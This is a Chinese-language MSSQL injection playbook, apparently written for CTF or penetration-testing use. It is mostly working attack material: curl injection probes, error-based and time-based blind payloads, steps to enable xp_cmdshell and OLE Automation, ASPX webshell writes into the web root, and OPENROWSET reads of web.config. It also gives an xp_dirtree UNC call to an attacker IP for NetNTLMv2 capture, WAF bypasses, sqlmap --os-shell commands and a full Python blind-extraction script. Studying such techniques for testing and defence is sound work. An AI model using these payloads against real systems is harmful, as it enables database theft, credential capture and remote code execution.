---
title: MSSQL 注入
categories: ["web"]
topics: ["MSSQL 注入", "xp_cmdshell 提权", "OPENROWSET 读文件", "OLE Automation 执行"]
signals: ["xp_cmdshell", "@@version", "WAITFOR DELAY", "sp_configure", "OPENROWSET"]
load_when: 报错含 Microsoft SQL Server/Incorrect syntax near、栈里出现 sqlsrv/mssql/System.Data.SqlClient，或需要在 MSSQL 上判权限、读文件、开命令执行时加载。
---

# MSSQL 注入

> **适用版本**：SQL Server 2005–2022；`sys.databases`/`sys.sql_modules` 自 2005 起可用；`xp_cmdshell` 自 2005 默认关闭；`OFFSET ... FETCH` 自 2012 起；`STRING_AGG` 自 2017 起
> **最后更新**：2026-12-05
> **覆盖**：版本/权限判定、错误与时间盲注、堆叠注入、`xp_cmdshell`、`sp_configure`、`OPENROWSET`、OLE Automation、`xp_dirtree` 外带
> **参考**：Microsoft Learn（sp_configure/xp_cmdshell/OPENROWSET/OLE）、OWASP WSTG、PortSwigger SQLi Cheat Sheet（见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：MSSQL 的报错带 `Msg`/`Level`/`State` 三元组，几乎可以一眼确认。

- 报错形态：`Msg 102, Level 15, State 1, Line 1` + `Incorrect syntax near 'xxx'.`；`Msg 207` + `Invalid column name 'x'.`；`Msg 208: Invalid object name 'x'.`。
- 驱动栈：ASP.NET `System.Data.SqlClient`/`Microsoft.Data.SqlClient`、PHP `sqlsrv_*`/`mssql_*`、Python `pymssql`/`pyodbc`、Node `mssql`；异常文本常含 `SqlException`、`ODBC SQL Server Driver`。
- 语法：`@@version`、`TOP n`、`WAITFOR DELAY`、`+` 连接字符串、`[]`/`"` 引用标识符、`--` 注释、可嵌套 `/* */`。
- 默认端口 1433（UDP 1434 是浏览器服务）；常与 IIS/ASP.NET 同机。

**5 分钟命令清单**

```bash
# 1) 版本（错误回显或 UNION 都先拿这个）
curl -s "http://T/?id=1' AND 1=CONVERT(int,@@version)-- -"
# 2) 权限三连（决定后面能不能开 xp_cmdshell）
curl -s "http://T/?id=1' AND 1=CONVERT(int,IS_SRVROLEMEMBER('sysadmin'))-- -"
curl -s "http://T/?id=1' AND 1=CONVERT(int,HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER'))-- -"
# 3) 表名（当前库；MSSQL 无 group_concat）
curl -s "http://T/?id=0' UNION SELECT 1,(SELECT name FROM sys.objects WHERE type='U' FOR XML PATH('')),3-- -"
# 4) 堆叠是否可用（sqlsrv/mssql_query 的批处理一般放行）
time curl -s "http://T/?id=1';WAITFOR DELAY '0:0:3'-- -"
# 5) 命令执行通道（未开时应看到 Msg 15281）
curl -s "http://T/?id=1';EXEC xp_cmdshell 'whoami'-- -"
```

| 现象 | 推断 |
| --- | --- |
| `Msg 15281 ... component 'xp_cmdshell' ... turned off` | 功能存在但被关闭，需 `sp_configure` 打开（要 sysadmin） |
| `Msg 229 ... EXECUTE permission was denied on the object 'sp_configure'` | 不是 sysadmin/无 CONTROL SERVER，RCE 路线到此为止 |
| `Incorrect syntax near ';'` | 驱动拆语句或不许批处理，堆叠不可用 |
| `Conversion failed when converting the nvarchar value '...' to data type int` | 错误回显打开，值直接出现在报错里 |

## 核心知识点

### 1. 版本、库、身份与对象枚举

```sql
SELECT @@version;                                  -- 完整版本串，含 SP/CU 号
SELECT SERVERPROPERTY('ProductVersion'), SERVERPROPERTY('ProductLevel');
SELECT db_name(), DB_ID();
SELECT system_user, suser_sname(), user_name();    -- 登录名 / 库内用户
SELECT name, database_id FROM sys.databases;       -- 2005+
SELECT name FROM sys.objects WHERE type='U';       -- 当前库用户表
```

要点：MSSQL 有"登录名（login）→ 数据库用户（user）"两层映射，`system_user`/`suser_sname()` 是登录层、`user_name()` 是库内层；越权常见于 `EXECUTE AS` 与 `sysadmin` 成员判断。没有 `LIMIT`，用 `TOP n`（2012+ 也可 `OFFSET n ROWS FETCH NEXT m ROWS ONLY`）。

### 2. 权限判定（先判后用，别盲试）

```sql
SELECT IS_SRVROLEMEMBER('sysadmin');                  -- 1/0/NULL
SELECT IS_SRVROLEMEMBER('db_owner','appdb');
SELECT IS_MEMBER('db_owner');                         -- 当前库
SELECT HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER'); -- 1 即等价 sysadmin 能力
SELECT * FROM fn_my_permissions(NULL,'SERVER');       -- 服务器级权限清单
SELECT * FROM fn_my_permissions(NULL,'DATABASE');
```

判读：`IS_SRVROLEMEMBER('sysadmin')=1` → `sp_configure`/`xp_cmdshell`/`OPENROWSET`/OLE 全绿；`=0` → 只能读当前库、`WAITFOR` 与部分系统视图，RCE 需另找 `IMPERSONATE`、`EXECUTE AS`、可信数据库/`db_owner` 链；`NULL` → 当前登录在目标库无用户，跨库会报 `not able to access the database`。

### 3. 错误回显、时间盲注与堆叠

**错误回显**（值会原样吐在报错里，上限约 4000 字节）：

```sql
1' AND 1=CONVERT(int,(SELECT @@version))-- -
-- Msg 245: Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2019 ...' to data type int.
1' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sys.databases))-- -
```

**时间盲注**：

```sql
1';WAITFOR DELAY '0:0:5'-- -
1';IF (SELECT IS_SRVROLEMEMBER('sysadmin'))=1 WAITFOR DELAY '0:0:5'-- -
1';IF ASCII(SUBSTRING((SELECT TOP 1 name FROM sys.databases),1,1))>109 WAITFOR DELAY '0:0:3'-- -
```

`WAITFOR` 只能出现在批处理/语句层，不能塞进 UNION 子查询；等待时长受 `remote query timeout` 与 Web 超时限制，5–10 秒最稳。

**堆叠**：`;` 在 `sqlsrv_query`/`mssql_query` 的批处理里通常放行，因此 `EXEC`、`WAITFOR`、`sp_configure` 都能直接接在注入点后面；部分 ORM 与参数化查询会拒绝，先做时序探针再决定。

### 4. xp_cmdshell、sp_configure 与 OLE Automation

```sql
-- 开启（需 sysadmin 或 CONTROL SERVER）
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;           RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;          -- 收尾
```

关键报错：`Msg 15281 ... SQL Server blocked access to procedure 'sys.xp_cmdshell' of component 'xp_cmdshell' because this component is turned off`（功能关闭）；`Msg 229 ... EXECUTE permission was denied on the object 'sp_configure'`（无权限）；`Msg 15151: Cannot find the object "xp_cmdshell"`（实例未安装，极少见）。命令在 `sqlservr.exe` 服务账户（常见 `NT SERVICE\MSSQLSERVER` 或 `SYSTEM`）下执行，无交互桌面，回显是单列 `output`。

不落盘的替代：OLE Automation（不依赖 xp_cmdshell）：

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @o INT;
EXEC sp_OACreate 'WScript.Shell', @o OUTPUT;
EXEC sp_OAMethod @o, 'Run', NULL, 'cmd /c whoami > C:\inetpub\wwwroot\o.txt', 0, 1;
-- ADODB.Stream 写文件（能写二进制，比 echo 稳）
DECLARE @s INT;
EXEC sp_OACreate 'ADODB.Stream', @s OUTPUT;
EXEC sp_OAMethod @s, 'Open', NULL;
EXEC sp_OAMethod @s, 'Type', NULL, 2;
EXEC sp_OAMethod @s, 'WriteText', NULL, '<%@ Page Language="C#"%><% Response.Write("x"); %>';
EXEC sp_OAMethod @s, 'SaveToFile', NULL, 'C:\inetpub\wwwroot\s.aspx', 2;
```

报错判读：`Msg 15281 ... component 'Ole Automation Procedures'`（未开启）；`Msg 229 ... 'sp_OACreate'`（权限不足）；`sp_OACreate 'WScript.Shell'` 失败时试 `'Shell.Application'`、`'Scripting.FileSystemObject'`（随版本与加固而异，需实测）。

### 5. OPENROWSET 读文件与 xp_dirtree 外带

```sql
-- 读本地文件（BULK）
SELECT * FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS x;
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\flag.txt', SINGLE_BLOB) AS x;
-- 外带：让 sqlservr 主动连攻击机（默认对 public 开放）
EXEC master..xp_dirtree '\\10.10.14.7\share';
```

前提与报错：`BULK` 需 `ADMINISTER BULK OPERATIONS`（`bulkadmin`）或 sysadmin，路径以 `sqlservr.exe` 身份解析；`Msg 15281 ... component 'Ad Hoc Distributed Queries' ... turned off` 时需 `sp_configure 'Ad Hoc Distributed Queries',1; RECONFIGURE;`；`Msg 4861: Cannot bulk load because the file "..." could not be opened` → 路径错或服务账户无读权限（注意不是 Web 应用账户）。`xp_dirtree` 的 UNC 路径会触发 SMB 认证，配合 Responder 收 NetNTLMv2。

## 攻击链与解题流程

### Step 1 定方言、定列数、定通道

**目的**：确认 MSSQL，确认回显类型（UNION/错误/时间），测出列数，确认堆叠是否可用。
**命令**
```bash
curl -s "http://T/?id=1'" | grep -iE "Msg [0-9]+|Incorrect syntax|SqlException"
curl -s "http://T/?id=1' ORDER BY 1-- -"                     # 递增到 Msg 108/列越界
curl -s "http://T/?id=1' AND 1=CONVERT(int,@@version)-- -"    # 错误回显探针
time curl -s "http://T/?id=1';WAITFOR DELAY '0:0:3'-- -"      # 堆叠+时序探针
```
**前提**：`'` 能改变语义；`--` 后带换行或空白。
**失败分支**：`'` 无反应 → 试数字型 `1 AND 1=1`、试 `1;` 直接堆叠；`ORDER BY` 始终不报错 → 疑似参数化或注入点在 `LIKE` 内，改 `%' AND 1=1-- -`；UNION 报 `All queries combined using a UNION ... must have an equal number of expressions` → 继续二分列数。

### Step 2 判权限

**目的**：把"能不能开 xp_cmdshell"提前问清楚，避免在 `sp_configure` 上反复撞 229。
**命令**
```sql
1' AND 1=CONVERT(int,IS_SRVROLEMEMBER('sysadmin'))-- -
1' AND 1=CONVERT(int,HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER'))-- -
1' AND 1=CONVERT(int,IS_SRVROLEMEMBER('db_owner'))-- -
0' UNION SELECT 1,(SELECT permission_name FROM fn_my_permissions(NULL,'SERVER') FOR XML PATH('')),3-- -
```
**前提**：至少一个通道可用。
**失败分支**：三个查询都 500 → 用时间盲注版 `IF (IS_SRVROLEMEMBER('sysadmin'))=1 WAITFOR DELAY '0:0:3'`；`fn_my_permissions` 被拦 → 退回 `IS_SRVROLEMEMBER` 单点判断。

### Step 3 拖数据

**目的**：库名、表名、凭据、flag 一次取出，减少请求数。
**命令**
```sql
0' UNION SELECT 1,(SELECT name+CHAR(124) FROM sys.databases FOR XML PATH('')),3-- -
0' UNION SELECT 1,(SELECT name+CHAR(124) FROM sys.objects WHERE type='U' FOR XML PATH('')),3-- -
0' UNION SELECT 1,(SELECT name+CHAR(124) FROM sys.columns WHERE object_id=OBJECT_ID('users') FOR XML PATH('')),3-- -
```
**前提**：UNION 回显可用或错误回显可用。
**失败分支**：`FOR XML` 被 WAF → 用 `STUFF` + 逗号前缀；XML 被 HTML 转义 → 只取 `CHAR(124)` 分隔的纯文本；超长 → `SUBSTRING(...,1,200)` 分段（错误回显上限约 4000）。

### Step 4 读文件 / 开命令执行

**目的**：从数据窃取升级到文件读取与 RCE。
**命令**
```sql
1';SELECT * FROM OPENROWSET(BULK 'C:\flag.txt', SINGLE_CLOB) AS x-- -
1';EXEC sp_configure 'show advanced options',1;RECONFIGURE-- -
1';EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE-- -
1';EXEC xp_cmdshell 'whoami'-- -
1';EXEC xp_cmdshell 'echo ^<% Response.Write("ok"); %^> > C:\inetpub\wwwroot\s.aspx'-- -
```
**前提**：堆叠可用；sysadmin 或对应角色；Web 根路径已知（`C:\inetpub\wwwroot`、`C:\xampp\htdocs`、应用目录）。
**失败分支**：`Msg 15281` → 功能未开且无权限开，转 `xp_dirtree` 外带或纯数据窃取；`echo` 写文件被 cmd 的 `<`/`>` 吃掉 → 用 OLE `ADODB.Stream` 或 `certutil -decode`；写进去 404 → 路径错，先 `xp_dirtree` 列目录。

### Step 5 提权与横向

**目的**：从普通登录升到 sysadmin，或跳到同实例其他库/内网其他实例。
**命令**
```sql
SELECT name, type_desc, is_disabled FROM sys.server_principals;
EXECUTE AS LOGIN = 'sa'; SELECT IS_SRVROLEMEMBER('sysadmin'); REVERT;   -- 需 IMPERSONATE
```
**前提**：存在可冒充主体、可信数据库配置，或 `msdb` 角色。
**失败分支**：`Cannot execute as the server principal ... because "x" does not exist` 或权限拒绝 → 该路线不可用；`ALTER AUTHORIZATION` 权限不足 → 需 `TAKE OWNERSHIP`/`ALTER ANY SCHEMA`；`Server 'x' is not configured for RPC` → 只能 `OPENQUERY` 只读。

## 常见变体与绕过

| 维度 | 变体 | 对策 |
| --- | --- | --- |
| 关键字 WAF | `xp_cmdshell` 被拦 | `EXEC('xp_'+'cmdshell ''whoami''')`、`EXEC master..xp_cmdshell`、`EXEC [sys].[xp_cmdshell]` |
| 空白 | 空格过滤 | `/**/`、`%09`、`%0a`，或 `CHAR(32)` 拼接后动态 `EXEC` |
| 引号 | 单引号被转义 | 数字型注入；`CHAR(119)+CHAR(104)+...` 拼命令 |
| 堆叠 | `;` 被丢 | 用 `IF`/`CASE` 或子查询；错误/时间盲注兜底 |
| 权限 | 非 sysadmin | 只用 `sys.*` 可见对象；`xp_dirtree` 对 `public` 常开放 |
| 输出 | 结果被截断 | `SUBSTRING(...,1,200)` 分段；`FOR XML PATH('')` 结果过大时更明显 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本要求 | 用途 | 备注 |
| --- | --- | --- | --- |
| sqlmap | ≥ 1.7 | 自动探测/堆叠/`--os-shell` | `--dbms=MSSQL` 避免误判 |
| impacket（mssqlclient.py） | 0.11+ | 直连 1433 认证与执行 | `-windows-auth`、`enable_xp_cmdshell` |
| Responder | 任意 | 收 `xp_dirtree` 触发的 NetNTLMv2 | 攻击机监听 SMB |

```bash
sqlmap -u "http://T/?id=1" --dbms=MSSQL --technique=SUE --batch
sqlmap -u "http://T/?id=1" --dbms=MSSQL --os-shell
sqlmap -u "http://T/?id=1" --dbms=MSSQL --file-read="C:\\inetpub\\wwwroot\\web.config"
python3 mssqlclient.py 'sa:Passw0rd@10.0.0.5' -windows-auth      # 进入后 enable_xp_cmdshell
```

```python
#!/usr/bin/env python3
# mssql_blind.py —— WAITFOR 时间盲注 + 二分，带基线校准
import sys, time, requests

URL, PARAM, DELAY = "http://T/", "id", 3
BASE = None

def timed(payload: str) -> float:
    t0 = time.time()
    try:
        requests.get(URL, params={PARAM: payload}, timeout=DELAY + 10)
    except requests.RequestException:
        pass
    return time.time() - t0

def cond(expr: str) -> bool:
    global BASE
    payload = f"1';IF ({expr}) WAITFOR DELAY '0:0:{DELAY}'-- -"
    elapsed = timed(payload)
    if BASE is None:
        BASE = timed(f"1';WAITFOR DELAY '0:0:0'-- -")
    return elapsed > BASE + DELAY * 0.6

def extract(expr: str, maxlen: int = 64) -> str:
    out = ""
    for pos in range(1, maxlen + 1):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi) // 2
            if cond(f"ASCII(SUBSTRING(({expr}),{pos},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo == 0:
            break
        out += chr(lo)
        print(f"\r{out}", end="", flush=True)
    return out

if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "(SELECT TOP 1 name FROM sys.databases)"
    print("baseline:", cond("1=1"), cond("1=2"))
    print("\nresult:", extract(expr))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 `group_concat`/`LIMIT` | `'group_concat' is not a recognized built-in function name` | 改 `FOR XML PATH('')` 或 2017+ 的 `STRING_AGG`；分页用 `TOP` |
| `--` 后没换行 | 后续 payload 被注释，条件恒真/恒假 | payload 末尾 `--%0a`，Burp 里允许换行 |
| 直接 `EXEC sp_configure` 报 229 | 以为功能不存在 | 先判 `IS_SRVROLEMEMBER('sysadmin')`，229 是权限不是开关 |
| `xp_cmdshell` 输出为空 | 命令执行了但没回显 | 重定向到文件再 `OPENROWSET` 读，或 `>>` 追加后读 |
| `OPENROWSET(BULK)` 路径错 | `Msg 4861 could not be opened` | 路径按 `sqlservr.exe` 视角写，Web 根常为 `C:\inetpub\wwwroot` |
| 时间盲注全 False | HTTP 超时截断 | `DELAY` 降到 2–3 秒，确认 Web 服务器 `requestTimeout` |

## 进阶方向

1. **提权链**：`IMPERSONATE`、`EXECUTE AS OWNER` 所有权链、可信数据库（`TRUSTWORTHY ON`）+ `db_owner`、`msdb` 作业的 CmdExec 子系统，整理成"public → sysadmin"清单。
2. **CLR 与程序集**：`clr enabled` 后的 `CREATE ASSEMBLY` + `EXTERNAL_ACCESS`/`UNSAFE` 权限集，以及新版严格签名校验对利用的影响。
3. **外带与免杀**：`xp_dirtree`/`OPENROWSET` 的 DNS/SMB 外带、`sqlservr` 出网策略差异、链接服务器写数据的稳定通道。

## 参考来源

1. Microsoft Learn — sp_configure（含 show advanced options） — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-configure-transact-sql（访问于 2026-12-05）
2. Microsoft Learn — xp_cmdshell — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql（访问于 2026-12-05）
3. Microsoft Learn — OPENROWSET（BULK 与分布式查询） — https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql（访问于 2026-12-05）
4. Microsoft Learn — OLE Automation 存储过程 — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/ole-automation-stored-procedures-transact-sql（访问于 2026-12-05）
5. Microsoft Learn — WAITFOR — https://learn.microsoft.com/en-us/sql/t-sql/language-elements/waitfor-transact-sql（访问于 2026-12-05）
6. Microsoft Learn — IS_SRVROLEMEMBER — https://learn.microsoft.com/en-us/sql/t-sql/functions/is-srvrolemember-transact-sql（访问于 2026-12-05）
7. Microsoft Learn — xp_dirtree — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-dirtree-transact-sql（访问于 2026-12-05）
8. OWASP — WSTG: Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection（访问于 2026-12-05）
9. PortSwigger — SQL injection cheat sheet — https://portswigger.net/web-security/sql-injection/cheat-sheet（访问于 2026-12-05）
